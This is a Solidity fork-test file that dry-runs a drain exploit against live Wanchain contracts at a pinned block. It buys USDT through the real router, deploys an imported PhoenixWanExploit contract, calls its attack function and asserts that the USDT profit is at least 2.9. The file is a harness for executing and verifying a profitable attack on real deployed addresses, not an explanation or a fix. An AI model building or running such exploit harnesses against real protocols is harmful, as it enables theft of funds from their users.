// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

import "../src/PhoenixWanExploit.sol";

interface VmX255 {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function deal(address who, uint256 newBalance) external;
}

/// @notice Fork dry-run at Wanchain pin 47970077. Uses a local WAN balance deal (simulation only)
/// to buy 250 WAN of USDT, approve the exploit contract, and execute the full path.
contract ForkDryRun255 {
    VmX255 constant vm = VmX255(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant USDT = 0x11e77E27Af5539872efEd10abaA0b408cfd9fBBD;
    address constant ROUTER = 0xeA300406FE2eED9CD2bF5c47D01BECa8Ad294Ec1;
    address constant WWAN = 0xdabD997aE5E4799BE47d6E69D9431615CBa28f48;

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    function testForkDrain() public {
        vm.createSelectFork(vm.envString("RPC_URL"), 47970077);
        vm.deal(address(this), 2000 ether);

        // Buy USDT with 250 WAN exactly as in the dossier PoC.
        address[] memory path = new address[](2);
        path[0] = WWAN;
        path[1] = USDT;
        uint256[] memory q = IRouterX(ROUTER).getAmountsOut(250 ether, path);
        require(q[1] >= 1_900_000, "WAN/USDT quote too low");
        // Router exposes swapExactETHForTokens in the V2 router ABI.
        (bool ok,) = ROUTER.call{value: 250 ether}(
            abi.encodeWithSignature(
                "swapExactETHForTokens(uint256,address[],address,uint256)",
                0, path, address(this), block.timestamp
            )
        );
        require(ok, "WAN->USDT swap failed");

        uint256 startBal = IERC20X(USDT).balanceOf(address(this));
        PhoenixWanExploit exploit = new PhoenixWanExploit();
        (uint256 amountUsdt, uint256 totalPulled) = exploit.quoteRequired();

        require(IERC20X(USDT).approve(address(exploit), type(uint256).max), "approve exploit");
        uint256 profit = exploit.attack(2_900_000);
        uint256 endBal = IERC20X(USDT).balanceOf(address(this));

        emit log_named_uint("amountUsdt", amountUsdt);
        emit log_named_uint("totalPulled", totalPulled);
        emit log_named_uint("usdt_start", startBal);
        emit log_named_uint("usdt_end", endBal);
        emit log_named_uint("usdt_profit_fork", profit);
        emit log_named_uint("usdt_profit_delta", endBal - startBal);
        require(profit == endBal - startBal, "delta mismatch");
        require(profit >= 2_900_000, "profit below 2.9 USDT");
    }
}
